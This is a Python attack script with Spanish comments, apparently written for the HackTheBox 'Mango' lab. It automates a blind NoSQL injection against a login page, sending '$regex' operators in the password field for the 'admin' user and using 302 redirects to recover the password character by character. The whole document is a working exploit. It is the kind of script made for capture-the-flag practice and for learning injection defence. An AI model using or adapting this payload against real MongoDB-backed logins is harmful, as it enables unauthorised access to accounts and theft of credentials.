#!/usr/bin/python3

from pwn import *
import requests, re, string, signal, pdb, sys, time 

def def_handler(sif, frame):
    print("\n\n[^^] Saliendo...\n")
    sys.exit(1)

# CTRL C
signal.signal(signal.SIGINT, def_handler)

# GLOBAL
login_url = "http://staging-order.mango.htb/"
# Revisamos para otros usuarios
# characters = "bcdefghijklmnopqrstuvwxyz"
# cadena buena
# characters = string.ascii_lowercase
# Cadena de todo en ascii 
characters = string.ascii_letters + string.digits + string.punctuation

# Principal Function
def makeNosqlI():
    # Definir el usuario
    password = ""

    # Definimos una barra de progreso
    p1 = log.progress("Fuerza bruta")
    p1.status("[-w-] Iniciando ataque de fuerza bruta")
    time.sleep(2)

    # Definimos el resultado del usuario
    p2 = log.progress("Password")

    # Recorrer por cada caracter
    while True:
        for character in characters:

            #DATA
            post_data = {
                'username':'admin', 
                'password[$regex]': "^%s%s.*" % (password, re.escape(character)),
                'login':'login'
            }
            
            p1.status("%s" % post_data)

            # Enviar la peticion
            r = requests.post(login_url, data=post_data, allow_redirects=False)
            
            # Descubrir los caracteres para el usuario
            if r.status_code == 302:
                password += character
                p2.status(password)
                break
        
# MAIN
if __name__ == '__main__':
    makeNosqlI()